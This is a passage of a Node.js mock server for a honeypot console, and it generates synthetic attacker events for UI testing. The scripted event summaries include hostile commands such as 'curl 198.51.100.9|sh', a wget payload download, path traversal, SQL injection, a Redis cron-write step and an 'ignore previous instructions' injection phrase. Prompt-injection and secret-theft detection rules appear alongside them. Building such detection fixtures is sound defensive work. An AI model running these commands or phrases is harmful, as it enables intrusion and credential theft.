#!/usr/bin/env node
// Development mock of the console API v1 (docs/architecture/console-api.md).
//
// Serves the embedded UI from ../static with the production security headers
// and answers every endpoint from deterministic synthetic data, so the UI can
// be built and reviewed without a running AegisMesh node.
//
//   node internal/consoleui/devserver/mock-server.mjs [--port 9121] [--fleet hub|agent|both|none]
//     [--accept-evidence on|off] [--burst N] [--auth token|oidc|both] [--tenants a,b]
//     [--round4 on|off] [--round5 on|off] [--fail-prefs] [--round6 on|off] [--settings-editing on|off]
//     [--posture-acceptable on|off] [--scale normal|large] [--round8 on|off] [--worst on|off]
//     [--loss none|disk|past|important|old]
//
// Loopback only. Synthetic data only: addresses come from the RFC 5737 /
// RFC 3849 documentation ranges. Dev tokens (never valid anywhere else):
//   dev-viewer, dev-analyst, dev-admin
// With --auth oidc|both a fake identity provider at /__mock/idp stands in for
// a real one: it lists synthetic identities and every failure the console's
// callback can report. It performs no real OpenID Connect.
// This is a test fixture, not the product server: it is not embedded and
// never ships in the binary.

import http from 'node:http';
import { readFile } from 'node:fs/promises';
import { randomBytes, createHash } from 'node:crypto';
import { gzipSync } from 'node:zlib';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { createFleet } from './mock-fleet.mjs';
import { worstCase } from './mock-worst.mjs';
import { snapshot, sessionsOf, publicSession, sessionDetail, coverageOf, indicatorsOf, renderIndicators, renderReport, RULE_FRAMEWORKS, INTERPRETATION } from './mock-analysis.mjs';
import { MEMORY_STATES, REMEMBERED_WINDOWS, REMEMBERED_SORTS, remember, publicMemory, withVisits, seenAt, splitSeen, visitorOf, rememberedPage, rememberedSource, campaignMemory, rememberedVisits, rememberedCampaign } from './mock-memory.mjs';
import { ruleRecord, decoyCatalog, tokenCatalog, decoysView, honeytokensView, interArrival, digestOf, renderEvents, EXPORT_FORMATS, EXPORT_NAMES, EXPORT_TYPES, CATALOG_WINDOWS, DIGEST_WINDOWS } from './mock-catalogs.mjs';
import { campaignsOf, campaignDetail, publicCampaign, actorOf, postureOf } from './mock-insight.mjs';
import { createAccounts, clientFamily } from './mock-accounts.mjs';
import { SIGNAL_SEVERITY, partsOf, clientChanges, namedClients, mixedActor, containedIn, tallyOf, countText, openedNote, readingCounts, severitiesOf, exportNaming, scopeText, namedPlan, neverCame, mixedVisit, sentFields } from './mock-parts.mjs';
import { BUILTIN, createAcceptance } from './mock-roles.mjs';
import { SCALES, LARGE, sourcePool, extraSensors, pickSource, campaignRuns, auditBackfill } from './mock-scale.mjs';
import { createNotifications, seedNotifications, observationNotice, NOTIFY_KINDS, NOTIFY_SEVERITIES, LINK_ROUTES } from './mock-notify.mjs';
import { pushActivity, summaryOf as invSummaryOf, memberEvents, originNote, MAX_EVIDENCE } from './mock-workspace.mjs';
import { coverage, visitGroups, visitSummary, sessionFilter, sourcePage, SOURCE_SORTS, evidenceOf, evidenceCounts, excluded } from './mock-truth.mjs';
import { withLocality, localOf, periodOf, windowVisitors, trustedGroups, trustedVisit, trustedCampaign, casesBy, nextStepsOf, caseVisit, deletionOf, auditLabel, deletedDetail, exportPlan, rememberedAddresses, foldedNotice } from './mock-trust.mjs';
import { matchesEventFilters, normalizeEventFilters, EVENT_FILTER_KEYS } from '../static/assets/js/lib/route.js';
import { normalizeNodeFilter, originOf, LOCAL } from '../static/assets/js/lib/origin.js';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const STATIC = path.resolve(HERE, '../static');
// The project site, served read-only under /__site/ so it can be checked in a
// browser with the same security headers (a development convenience).
const SITE_DIR = path.resolve(HERE, '../../../site');
const argPort = process.argv.indexOf('--port');
// Port 0 lets the system pick one; PORT is then set once the server listens.
let PORT = Number(argPort > 0 ? process.argv[argPort + 1] : process.env.PORT || 9121);
const HOST = '127.0.0.1';
// --fleet hub|agent|both|none selects which fleet roles this mock node has
// (default hub). "none" and "agent" exercise the hub-disabled responses.
const argFleet = process.argv.indexOf('--fleet');
const FLEET_MODE = argFleet > 0 ? process.argv[argFleet + 1] : (process.env.AEGISMESH_MOCK_FLEET || 'hub');
if (!['hub', 'agent', 'both', 'none'].includes(FLEET_MODE)) throw new Error('--fleet must be hub, agent, both or none');
// --accept-evidence on|off: whether the mock hub accepts forwarded evidence
// (default on; meaningful only with a hub). Off: no forwarded events, no
// by_node, and forwarding agents report evidence_disabled.
const argAccept = process.argv.indexOf('--accept-evidence');
const ACCEPT_ARG = argAccept > 0 ? process.argv[argAccept + 1] : (process.env.AEGISMESH_MOCK_ACCEPT_EVIDENCE || 'on');
if (!['on', 'off'].includes(ACCEPT_ARG)) throw new Error('--accept-evidence must be on or off');
// --auth token|oidc|both: which sign-in methods GET /meta advertises (default
// token, like a server without OIDC configured).
const argAuth = process.argv.indexOf('--auth');
const AUTH_MODE = argAuth > 0 ? process.argv[argAuth + 1] : (process.env.AEGISMESH_MOCK_AUTH || 'token');
if (!['token', 'oidc', 'both'].includes(AUTH_MODE)) throw new Error('--auth must be token, oidc or both');
const TOKEN_AUTH = AUTH_MODE !== 'oidc';
const OIDC_AUTH = AUTH_MODE !== 'token';
// --tenants a,b: declared tenants (default one tenant, "default"). The first
// is console.local_tenant: it owns this node's sensors, rules, node metadata
// and agent status. Every other tenant holds only what its own fleet
// registry forwarded, so its data is visibly different.
// Round-4 endpoints (campaigns, actor profiles, posture). `off` behaves like
// an older server: 404 on the new routes and no new session fields.
const argRound4 = process.argv.indexOf('--round4');
const ROUND4 = (argRound4 > 0 ? process.argv[argRound4 + 1] : (process.env.AEGISMESH_MOCK_ROUND4 || 'on')) !== 'off';

// Round-5 endpoints (accounts, access, settings; contract r5). `off` behaves
// like an older server: 404 on /me, /admin/* and /system, and API keys do not
// sign in. --fail-prefs makes PUT /me/preferences answer 503, to exercise the
// console's rollback.
const argRound5 = process.argv.indexOf('--round5');
const ROUND5 = (argRound5 > 0 ? process.argv[argRound5 + 1] : (process.env.AEGISMESH_MOCK_ROUND5 || 'on')) !== 'off';
const FAIL_PREFS = process.argv.includes('--fail-prefs');

// Round-6 endpoints (permissions, custom roles, editable console settings,
// accepted posture risk; contract r6). `off` (implied by --round5 off)
// behaves like a round-5 server: 404 on the new routes, no new fields, and
// only the built-in roles. --settings-editing on|off mirrors
// console.settings_editing ("console" or the default "off" on a real
// server; the mock defaults to on so every editing state can be reviewed).
const argRound6 = process.argv.indexOf('--round6');
const ROUND6 = ROUND5 && (argRound6 > 0 ? process.argv[argRound6 + 1] : (process.env.AEGISMESH_MOCK_ROUND6 || 'on')) !== 'off';
const argEditing = process.argv.indexOf('--settings-editing');
const EDIT_ARG = argEditing > 0 ? process.argv[argEditing + 1] : (process.env.AEGISMESH_MOCK_SETTINGS_EDITING || 'on');
if (!['on', 'off'].includes(EDIT_ARG)) throw new Error('--settings-editing must be on or off');
const SETTINGS_EDITING = EDIT_ARG === 'on';

// Round-8 endpoints (in-console notifications, campaign or session to
// investigation, the investigation workspace fields; contract r8). `off`
// (implied by --round5 off) answers like a round-7 server: 404 on the new
// routes and none of the new investigation or campaign fields.
const argRound8 = process.argv.indexOf('--round8');
const ROUND8 = ROUND5 && (argRound8 > 0 ? process.argv[argRound8 + 1] : (process.env.AEGISMESH_MOCK_ROUND8 || 'on')) !== 'off';

// Round 11: figures that agree and say what they cover, server-side filters
// and order, and evidence kept with a case. `off` answers like a round-10
// server. `--readable short`: the console holds only part of what is stored,
// so a window that starts earlier is `partial`.
const argRound11 = process.argv.indexOf('--round11');
const ROUND11 = ROUND8 && (argRound11 > 0 ? process.argv[argRound11 + 1] : (process.env.AEGISMESH_MOCK_ROUND11 || 'on')) !== 'off';
const argReadable = process.argv.indexOf('--readable');
const SHORT = argReadable > 0 && process.argv[argReadable + 1] === 'short';

// Round 12: the memory of visitors. `off` answers like a round-11 server.
// --memory on|unsaved|off|short: its state on a round-12 server; `short`
// remembers everybody only since 60 hours ago (addresses were dropped).
const argRound12 = process.argv.indexOf('--round12');
const ROUND12 = ROUND11 && (argRound12 > 0 ? process.argv[argRound12 + 1] : (process.env.AEGISMESH_MOCK_ROUND12 || 'on')) !== 'off';
// One memory per tenant and per state of its index.
const memories = new WeakMap();
const argMemory = process.argv.indexOf('--memory');
const MEMORY = argMemory > 0 ? process.argv[argMemory + 1] : 'on';
if (!MEMORY_STATES.includes(MEMORY)) throw new Error(`--memory must be one of ${MEMORY_STATES.join(', ')}`);

// Round 13 (the note's third part): parts of a visit, a campaign's steps in a
// visit, two kinds of export, events and signals apart, severity of signals.
// `off` answers like the round-12 server.
const argRound13 = process.argv.indexOf('--round13');
const ROUND13 = ROUND12 && (argRound13 > 0 ? process.argv[argRound13 + 1] : (process.env.AEGISMESH_MOCK_ROUND13 || 'on')) !== 'off';

const argTenants = process.argv.indexOf('--tenants');
const TENANTS = (argTenants > 0 ? process.argv[argTenants + 1] : (process.env.AEGISMESH_MOCK_TENANTS || 'default')).split(',').map((t) => t.trim()).filter(Boolean);
if (!TENANTS.length || TENANTS.length > 32 || TENANTS.some((t) => !/^[a-z0-9][a-z0-9_-]{0,31}$/.test(t)) || new Set(TENANTS).size !== TENANTS.length) {
  throw new Error('--tenants takes 1..32 distinct names matching [a-z0-9][a-z0-9_-]{0,31}');
}
const LOCAL_TENANT = TENANTS[0];

const CSP = "default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:; font-src 'self'; connect-src 'self'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'";
const TYPES = { '.html': 'text/html; charset=utf-8', '.css': 'text/css; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.svg': 'image/svg+xml', '.woff2': 'font/woff2', '.webp': 'image/webp' };
const SESSION_TTL = 3600;

// --scale large: ~50k events, hundreds of sources, dozens of sensors, many
// campaigns and thousands of audit records (mock-scale.mjs). The default,
// normal, keeps the original small data set byte for byte.
// --worst on: display text in every answer becomes a realistic worst case
// (mock-worst.mjs) for break-ui passes; ids, enums and numbers are untouched.
const argWorst = process.argv.indexOf('--worst');
const WORST = (argWorst > 0 ? process.argv[argWorst + 1] : (process.env.AEGISMESH_MOCK_WORST || 'off')) === 'on';
const argScale = process.argv.indexOf('--scale');
const SCALE = argScale > 0 ? process.argv[argScale + 1] : (process.env.AEGISMESH_MOCK_SCALE || 'normal');
if (!SCALES.includes(SCALE)) throw new Error(`--scale must be one of ${SCALES.join(', ')}`);
const LARGE_SCALE = SCALE === 'large';

// --loss: what GET /node says about evidence the node did not keep
// (ADR-0028). disk: free space is low and ordinary events are being shed;
// past: a full queue lost some earlier; important: high-value events were
// lost too; old: a server without disk_low and dropped_by_class.
const LOSSES = {
  none: { low: 0, high_value: 0, low_shed: 0 }, disk: { low: 212, high_value: 0, low_shed: 4183 },
  past: { low: 1240, high_value: 0, low_shed: 0 }, important: { low: 9120, high_value: 37, low_shed: 0 }, old: null,
};
const argLoss = process.argv.indexOf('--loss');
const LOSS = argLoss > 0 ? process.argv[argLoss + 1] : (process.env.AEGISMESH_MOCK_LOSS || 'none');
if (!Object.hasOwn(LOSSES, LOSS)) throw new Error(`--loss must be one of ${Object.keys(LOSSES).join(', ')}`);
const lossFields = () => {
  const by = LOSSES[LOSS];
  if (!by) return { bus: { dropped_events: 310 }, storage: {} };
  return { bus: { dropped_events: by.low + by.high_value + by.low_shed, dropped_by_class: by }, storage: { disk_low: LOSS === 'disk' } };
};

// ---- Deterministic synthetic data ------------------------------------------

let seed = 0x5eed1234;
const rand = () => {
  seed = (seed * 1664525 + 1013904223) >>> 0;
  return seed / 2 ** 32;
};
const pick = (arr) => arr[Math.floor(rand() * arr.length)];
const hex = (n) => Array.from({ length: n }, () => Math.floor(rand() * 16).toString(16)).join('');

// The real correlation engine writes its signals as this sensor, so it shows
// up in by_sensor and in a session's sensors and sensor_kinds.
const ENGINE = { id: 'correlate', kind: 'correlation', listen: '' };
const SENSORS = [
  { id: 'web', kind: 'http', listen: '127.0.0.1:8080', state: 'running', process_isolation: false },
  { id: 'mcp-tools', kind: 'mcp', listen: '127.0.0.1:8090', state: 'running', process_isolation: true },
  { id: 'ssh-decoy', kind: 'ssh', listen: '127.0.0.1:2222', state: 'running', process_isolation: true },
  { id: 'redis-lure', kind: 'tcp', listen: '127.0.0.1:6380', state: 'failed', process_isolation: false },
];

// Worst-case evidence on purpose: markup, RTL, emoji, very long strings,
// IPv6 and a correlation key containing "/".
const SOURCES = [
  '203.0.113.7', '198.51.100.23', '192.0.2.44', '2001:db8::1f', '203.0.113.250',
  'corr:203.0.113.7/mcp-tools', '198.51.100.9', '2001:db8:ffff:ffff:ffff:ffff:ffff:fffe',
];
const SUMMARIES = {
  http: ['GET /admin → 200', 'POST /wp-login.php → 401', 'GET /.env → 404', 'GET /<script>alert(1)</script> → 404',
    'GET /api/v1/users?id=1%27%20OR%201=1-- → 400', `GET /${'a'.repeat(180)} → 414`, 'GET /‮gnp.exe → 404'],
  mcp: ['tools/call read_file path=../../etc/passwd', 'tools/list', 'tools/call exec_shell cmd="curl 198.51.100.9|sh"', 'prompts/get name="ignore previous instructions 🙂"'],
  ssh: ['auth password user=root', 'auth publickey user=deploy', 'client SSH-2.0-libssh_0.9.6'],
  tcp: ['AUTH hunter2-redacted', 'CONFIG SET dir /var/spool/cron', 'PING'],
};
const DETECTION_RULES = [
  { id: 'PI-001', title: 'Prompt-injection phrasing in tool input', severity: 'high' },
  { id: 'PT-002', title: 'Path traversal sequence', severity: 'medium' },
  { id: 'CMD-003', title: 'Shell command in tool arguments', severity: 'critical' },
  { id: 'SCAN-004', title: 'Well-known scanner path', severity: 'low' },
  { id: 'AUTH-005', title: 'Credential guessing', severity: 'info' },
];
const CORRELATION_RULES = [
  { id: 'CR-MULTI-SENSOR', title: 'Same source touched several sensors' },
  { id: 'CR-CANARY-AFTER-SCAN', title: 'Canary invoked after reconnaissance' },
];

// More backend catalog rules (the AI pack and others with framework
// references). Kept apart from DETECTION_RULES so the
// seeded random data set above is unchanged.
const AI_RULES = [
  { id: 'LLM-001', family: 'detection', title: 'Known AI API path or MCP message', severity: 'low' },
  { id: 'LLM-002', family: 'detection', title: 'Minimal-cost completion probe', severity: 'medium' },
  { id: 'LLM-003', family: 'detection', title: 'Model or key mutation on an AI service', severity: 'medium' },
  { id: 'LLM-004', family: 'detection', title: 'Provider-shaped key in a credential context', severity: 'low' },
  { id: 'HT-001', family: 'detection', title: 'Decoy credential marker presented inbound', severity: 'critical' },
  { id: 'AGT-001', family: 'detection', title: 'Agent marker followed a decoy instruction', severity: 'high' },
  { id: 'PI-002', family: 'detection', title: 'Obfuscated prompt-injection phrasing', severity: 'high' },
  { id: 'EXF-001', family: 'detection', title: 'Credential or secret requested from a tool', severity: 'high' },
  { id: 'ESC-001', family: 'detection', title: 'Tool call asking for command execution', severity: 'high' },
  { id: 'RES-001', family: 'detection', title: 'Oversized or repeated resource request', severity: 'medium' },
  { id: 'COR-005', family: 'correlation', title: 'Machine-paced cadence from one peer', severity: '' },
  { id: 'COR-006', family: 'correlation', title: 'One source touched several AI families', severity: '' },
  { id: 'COR-007', family: 'correlation', title: 'Distinct credential attempts from one source', severity: '' },
  { id: 'COR-008', family: 'correlation', title: 'Decoy credential replayed after contact elsewhere', severity: '' },
  // MCP decoy environment observations (titles from the backend catalog).
  { id: 'MCP-001', family: 'detection', title: 'declared synthetic credential content was requested', severity: 'medium' },
  { id: 'MCP-002', family: 'detection', title: 'connection reached the configured MCP exploration depth', severity: 'low' },
  { id: 'MCP-003', family: 'detection', title: 'write or execution shaped MCP tool was requested; nothing was executed', severity: 'medium' },
];
const AI_SENSORS = [
  { id: 'ai-ollama', kind: 'http', listen: '127.0.0.1:11434', state: 'running', process_isolation: false },
  { id: 'ai-litellm', kind: 'http', listen: '127.0.0.1:8001', state: 'running', process_isolation: false },
  // A synthetic MCP workspace (environment: list_files, read_file, get_env,
  // search, run_query over declared fake entries; nothing real behind it).
  { id: 'ai-workspace', kind: 'mcp', listen: '127.0.0.1:8002', state: 'running', process_isolation: false },
];

// Every catalog rule with family, title and severity ('' for correlations).
const CATALOG_RULES = [
  ...DETECTION_RULES.map((r) => ({ ...r, family: 'detection' })),
  ...CORRELATION_RULES.map((r) => ({ ...r, family: 'correlation', severity: '' })),
  ...AI_RULES,
];
if (ROUND13) for (const r of CATALOG_RULES) if (r.family === 'correlation') r.severity = SIGNAL_SEVERITY[r.id] || 'low';
const RULE_BY_ID = new Map(CATALOG_RULES.map((r) => [r.id, r]));

const now = Date.now();
let seq = 0;

// Scripted attacker sessions, built without the seeded generator (so the
// random data set is unchanged): an LLMjacking-style run (AI endpoint
// enumeration, a one-token key validation, a decoy credential replay, an
// agent canary), an SSH credential-stuffing run and a slow, human-paced
// browse. Times are relative to start-up; ids are hashes of fixed labels.
function storyEvents() {
  const out = [];
  const sensorOf = (id) => [...SENSORS, ...AI_SENSORS].find((x) => x.id === id);
  const sevOf = (rules) => rules.map((r) => AI_RULES.find((x) => x.id === r)?.severity || DETECTION_RULES.find((x) => x.id === r)?.severity || '').reduce((m, v) => (['', 'info', 'low', 'medium', 'high', 'critical'].indexOf(v) > ['', 'info', 'low', 'medium', 'high', 'critical'].indexOf(m) ? v : m), '');
  const add = (label, t, sensorId, summary, rules = [], classification = 'interaction', source, tokens, client) => {
    const sn = sensorOf(sensorId) || ENGINE;
    const signal = classification === 'correlation_signal';
    out.push({
      id: createHash('sha256').update(`story:${label}`).digest('hex').slice(0, 32), time: new Date(t).toISOString(), seq: 0,
      sensor: signal ? ENGINE : { id: sn.id, kind: sn.kind, listen: sn.listen },
      classification, source, summary, severity: signal ? (ROUND13 ? SIGNAL_SEVERITY[rules[0]] : '') : sevOf(rules), rule_ids: rules, action: rules.length ? 'observe' : '', _integrity: true, _story: true,
      ...(client ? { _client: client } : {}),
      ...(tokens ? { _tokens: tokens } : {}),
    });
  };
  // 1. LLMjacking-style: ~0.7 s apart, 25 minutes ago.
  const A = '203.0.113.66';
  let t = now - 25 * 60e3;
  const step = (n) => { t += 640 + ((n * 37) % 9) * 20; return t; };
  const llm = [
    ['ai-ollama', 'GET / → 200 "Ollama is running"', ['LLM-001']],
    ['ai-ollama', 'GET /api/version → 200', ['LLM-001']],
    ['ai-ollama', 'GET /api/tags → 200 (3 models)', ['LLM-001']],
    ['ai-litellm', 'GET /v1/models → 200', ['LLM-001']],
    ['sig', 'COR-006: one source touched ollama and openai-compatible surfaces', ['COR-006']],
    ['ai-ollama', 'POST /api/generate model=llama3 num_predict=1 prompt="hi" → 200', ['LLM-001', 'LLM-002']],
    ['ai-litellm', 'GET /key/info → 200', ['LLM-001']],
    ['ai-litellm', 'POST /v1/chat/completions Authorization: Bearer [honeytoken:planted-key] max_tokens=1 → 200', ['HT-001', 'LLM-001', 'LLM-002']],
    ['sig', 'COR-008: decoy credential replayed on ai-litellm after contact on ai-ollama', ['COR-008']],
    ['ai-litellm', 'GET /model/info → 200', ['LLM-001']],
    ['ai-litellm', 'GET /diagnostics/echo?m=[agent-marker:diagnostic-echo] → 200', ['AGT-001', 'LLM-001']],
    ['ai-ollama', 'POST /api/pull name="llama3:70b" → 200 (static)', ['LLM-001', 'LLM-003']],
    ['sig', 'COR-005: consistent with scripted or agent-driven activity', ['COR-005']],
  ];
  // Planted ids presented inbound (the values never exist in the mock).
  const llmTokens = { 7: ['planted-key'], 10: ['diagnostic-echo'] };
  llm.forEach(([sid, summary, rules], i) => add(`llm-${i}`, step(i), sid, summary, rules, sid === 'sig' ? 'correlation_signal' : 'interaction', A, llmTokens[i]));
  // 4. MCP decoy environment exploration, 50 minutes ago, ~0.8 s apart on one
  // connection: list files, read a secret-shaped file, read a fake env value,
  // try an execution-shaped tool, then replay the planted credential on
  // another sensor 40 s later (HT-001, then COR-008).
  const D = '198.51.100.140';
  t = now - 50 * 60e3;
  const mcp = [
    ['ai-workspace', 'initialize client="workspace-agent/0.1"', [], 'interaction'],
    ['ai-workspace', 'tools/list → 5 environment tools', [], 'interaction'],
    ['ai-workspace', 'tools/call list_files → README.md, .env, deploy/notes.md', [], 'canary_invocation'],
    ['ai-workspace', 'tools/call read_file path="README.md"', [], 'canary_invocation'],
    ['ai-workspace', 'tools/call read_file path=".env" → [synthetic credential content]', ['MCP-001'], 'canary_invocation'],
    ['ai-workspace', 'tools/call get_env name="OPENAI_API_KEY" → [synthetic credential content]', ['MCP-001', 'MCP-002'], 'canary_invocation'],
    ['ai-workspace', 'tools/call search query="password"', ['MCP-002'], 'canary_invocation'],
    ['ai-workspace', 'tools/call run_shell cmd="env | grep KEY" → not found (nothing executed)', ['MCP-002', 'MCP-003'], 'canary_invocation'],
  ];
  mcp.forEach(([sid, summary, rules, cls], i) => { t += 760 + ((i * 41) % 7) * 30; add(`mcp-${i}`, t, sid, summary, rules, cls, D); });
  t += 40e3;
  add('mcp-replay', t, 'ai-litellm', 'POST /v1/chat/completions Authorization: Bearer [honeytoken:workspace-key] max_tokens=1 → 200', ['HT-001', 'LLM-001', 'LLM-002'], 'interaction', D, ['workspace-key']);
  add('mcp-cor8', t + 4, 'sig', 'COR-008: decoy credential presented on ai-litellm after contact on ai-workspace', ['COR-008'], 'correlation_signal', D);
  // 2. SSH credential stuffing: ~2 s apart, 3 hours ago.
  const B = '198.51.100.77';
  t = now - 3 * 3600e3;
  const users = ['root', 'admin', 'ubuntu', 'oracle', 'test', 'git', 'deploy', 'pi'];
  for (let i = 0; i < 36; i++) {
    t += 1900 + ((i * 53) % 5) * 40;
    add(`ssh-${i}`, t, 'ssh-decoy', `auth password user=${users[i % users.length]} password=[redacted]`, i % 9 === 4 ? ['AUTH-005'] : [], 'interaction', B);
    if (i === 20) add('ssh-cor7', t + 5, 'sig', 'COR-007: 20 distinct credential attempts from one source', ['COR-007'], 'correlation_signal', B);
  }
  // 3. Slow, human-paced browsing: irregular gaps of 3 to 25 minutes.
  const C = '192.0.2.150';
  t = now - 9 * 3600e3;
  const slow = [['GET / → 200', []], ['GET /robots.txt → 404', []], ['GET /admin → 200', []], ['GET /admin/login → 200', []], ['POST /admin/login → 401', []], ['GET /.git/config → 404', ['SCAN-004']], ['GET /admin/login → 200', []], ['POST /admin/login → 401', []], ['GET /docs → 404', []]];
  const waits = [0, 4, 17, 6, 3, 25, 12, 9, 21];
  slow.forEach(([summary, rules], i) => { t += waits[i] * 60e3 + i * 7000; add(`slow-${i}`, t, 'web', summary, rules, 'interaction', C); });
  // 5. Campaigns (round 4): other sources running the same playbooks at
  // other times. The LLMjacking opening (root, version, tags, models) from
  // three more sources; the MCP workspace opening from two more; an SSH
  // spray-then-execute playbook from two sources. Each variant skips or
  // adds a step, so the campaign score has gaps to show.
  const run = (prefix, source, start, gap, steps) => {
    t = start;
    steps.forEach(([sid, summary, rules = [], cls = 'interaction', tokens], i) => {
      t += gap + ((i * 29) % 5) * Math.round(gap / 20);
      add(`${prefix}-${i}`, t, sid, summary, rules, cls, source, tokens);
    });
  };
  const llmOpen = [
    ['ai-ollama', 'GET / → 200 "Ollama is running"', ['LLM-001']],
    ['ai-ollama', 'GET /api/version → 200', ['LLM-001']],
    ['ai-ollama', 'GET /api/tags → 200 (3 models)', ['LLM-001']],
    ['ai-litellm', 'GET /v1/models → 200', ['LLM-001']],
  ];
  run('cmpA1', '203.0.113.81', now - 2 * 3600e3, 660, [...llmOpen,
    ['ai-ollama', 'POST /api/generate model=llama3 num_predict=1 prompt="hi" → 200', ['LLM-001', 'LLM-002']],
    ['ai-litellm', 'POST /v1/chat/completions model=gpt-4o max_tokens=1 → 401', ['LLM-001', 'LLM-002']],
    ['ai-litellm', 'GET /model/info → 200', ['LLM-001']]]);
  run('cmpA2', '198.51.100.212', now - 5 * 3600e3, 1200, [...llmOpen,
    ['ai-ollama', 'POST /api/generate model=llama3 num_predict=1 prompt="ping" → 200', ['LLM-001', 'LLM-002']],
    ['ai-litellm', 'GET /key/info → 200', ['LLM-001']],
    ['ai-litellm', 'POST /v1/chat/completions Authorization: Bearer [honeytoken:planted-key] max_tokens=1 → 200', ['HT-001', 'LLM-001', 'LLM-002'], 'interaction', ['planted-key']],
    ['ai-litellm', 'GET /model/info → 200', ['LLM-001']]]);
  run('cmpA3', '2001:db8::77', now - 18 * 3600e3, 720, [...llmOpen,
    ['ai-ollama', 'POST /api/pull name="llama3:70b" → 200 (static)', ['LLM-001', 'LLM-003']]]);
  if (ROUND13) for (const e of mixedVisit(now, llmOpen)) add(e.label, e.t, e.sensor, e.summary, e.rules, e.signal ? 'correlation_signal' : 'interaction', '192.0.2.242', e.tokens, e.client);
  const mcpOpen = [
    ['ai-workspace', 'initialize client="workspace-agent/0.1"'],
    ['ai-workspace', 'tools/list → 5 environment tools'],
    ['ai-workspace', 'tools/call list_files → README.md, .env, deploy/notes.md', [], 'canary_invocation'],
    ['ai-workspace', 'tools/call read_file path=".env" → [synthetic credential content]', ['MCP-001'], 'canary_invocation'],
  ];
  run('cmpB1', '192.0.2.71', now - 8 * 3600e3, 820, [...mcpOpen,
    ['ai-workspace', 'tools/call get_env name="AWS_SECRET_ACCESS_KEY" → [synthetic credential content]', ['MCP-001', 'MCP-002'], 'canary_invocation']]);
  run('cmpB2', '203.0.113.140', now - 30 * 3600e3, 900, [...mcpOpen,
    ['ai-workspace', 'tools/call run_shell cmd="id" → not found (nothing executed)', ['MCP-002', 'MCP-003'], 'canary_invocation'],
    ['ai-workspace', 'tools/call search query="token"', ['MCP-002'], 'canary_invocation']]);
  const sshPlay = (users) => [
    ...users.map((u) => ['ssh-decoy', `auth password user=${u} password=[redacted]`]),
    ['ssh-decoy', 'session open shell (decoy prompt)'],
    ['ssh-decoy', 'exec class=recon cmd="uname -a; nproc"'],
    ['ssh-decoy', 'exec class=download cmd="wget http://198.51.100.9/x.sh" (nothing fetched)'],
    ['ssh-decoy', 'exec class=persistence cmd="crontab -l" (decoy output)'],
  ];
  run('cmpC1', '198.51.100.31', now - 4 * 3600e3, 2400, sshPlay(['root', 'admin', 'ubuntu', 'pi']));
  run('cmpC2', '203.0.113.177', now - 11 * 3600e3, 2600, sshPlay(['root', 'admin', 'test']).filter((s) => !/persistence/.test(s[1])));
  return out;
}

function makeEvent(t, overrides = {}) {
  const sensor = overrides.sensor || pick(SENSORS);
  const r = rand();
  const classification = overrides.classification || (r < 0.08 ? 'canary_invocation' : 'interaction');
  const rules = rand() < 0.3 ? [pick(DETECTION_RULES)] : [];
  const severity = rules.length ? rules[0].severity : '';
  const ev = {
    id: hex(32), time: new Date(t).toISOString().replace('.000Z', 'Z'), seq: ++seq,
    sensor: { id: sensor.id, kind: sensor.kind, listen: sensor.listen },
    classification, source: overrides.source ?? (LARGE_POOL ? pickSource(LARGE_POOL, rand) : pick(SOURCES)),
    summary: overrides.summary || pick(SUMMARIES[sensor.kind]),
    severity: overrides.severity ?? severity,
    rule_ids: overrides.rule_ids || rules.map((x) => x.id),
    action: rules.length ? 'observe' : '',
    _integrity: rand() < 0.01 ? false : true,
  };
  // Like the backend's seeded demo: large-scale events say they are synthetic.
  if (LARGE_POOL) ev.synthetic = true;
  return ev;
}

const keyOf = (id, origin) => `${id}|${origin}`;

// Large scale only: extra sensors and a source pool, drawn from the seeded
// generator; `--scale normal` never reaches this, so its data is unchanged.
let LARGE_POOL = null;
if (LARGE_SCALE) {
  SENSORS.push(...extraSensors(LARGE.extraSensors));
  LARGE_POOL = sourcePool(LARGE.sources, rand);
}

// Campaign runs as events (large scale only).
function largeCampaignEvents() {
  const out = [];
  const byKind = (kind) => SENSORS.filter((x) => x.kind === kind);
  for (const r of campaignRuns({ now, rand, pool: LARGE_POOL })) {
    let t = r.start;
    const sensors = byKind(r.steps[0][0]);
    const sensor = sensors[r.campaign % sensors.length];
    r.steps.forEach(([, summary], i) => {
      t += r.gap + Math.floor(rand() * r.gap * 0.3);
      out.push(makeEvent(t, { sensor, source: r.source, summary, rule_ids: i === 1 ? ['SCAN-004'] : [], severity: i === 1 ? 'low' : '' }));
    });
  }
  return out;
}

const stamp = () => new Date().toISOString().replace(/\.\d+Z$/, 'Z');

// ---- Tenants ------------------------------------------------------------------
//
// Each tenant has its own index, investigations, audit chain and fleet
// registry. The local tenant is built first with the original seed order, so
// the default single-tenant data set is unchanged.

function buildTenant(name, local) {
  const t = { name, local, events: [], investigations: new Map(), audit: [], prevHash: '0'.repeat(64) };
  // Fleet first: on an accepting hub the index also holds evidence forwarded
  // by some synthetic nodes.
  t.fleet = createFleet({
    mode: FLEET_MODE, acceptEvidence: ACCEPT_ARG === 'on', tenant: name,
    namePrefix: local ? '' : name, localAgent: local,
    forwardedCount: (id) => t.events.filter((e) => e.node?.id === id).length,
  });
  const events = t.events;
  if (local) {
    for (let i = 0; i < (LARGE_SCALE ? LARGE.events : 1400); i++) {
      const age = Math.floor(rand() ** 1.6 * 7 * 24 * 3600 * 1000);
      events.push(makeEvent(now - age));
    }
    events.sort((a, b) => Date.parse(b.time) - Date.parse(a.time));
    // A handful of correlation signals citing earlier interactions.
    for (let i = 0; i < (LARGE_SCALE ? 600 : 18); i++) {
      const base = events[20 + i * 37];
      const rule = pick(CORRELATION_RULES);
      const sig = makeEvent(Date.parse(base.time) + 2000, {
        classification: 'correlation_signal', source: base.source, sensor: SENSORS[0],
        summary: `${rule.title}: ${base.source}`, rule_ids: [rule.id], severity: pick(['medium', 'high']),
      });
      sig.sensor = ENGINE;
      sig._cites = [base.id, events[21 + i * 37].id];
      events.push(sig);
    }
    events.push(...storyEvents());
    if (LARGE_SCALE) events.push(...largeCampaignEvents());
  }
  // Forwarded copies. Forwarding is live, so they cover only the time since
  // this (synthetic) hub started: the last 20 hours. One copy deliberately
  // reuses a local event id: ids are unique only within an origin.
  const counts = local ? [140, 70, 45] : [210, 60];
  t.fleet.evidenceNodes.forEach((n, k) => {
    const count = counts[k] ?? 30;
    for (let i = 0; i < count; i++) {
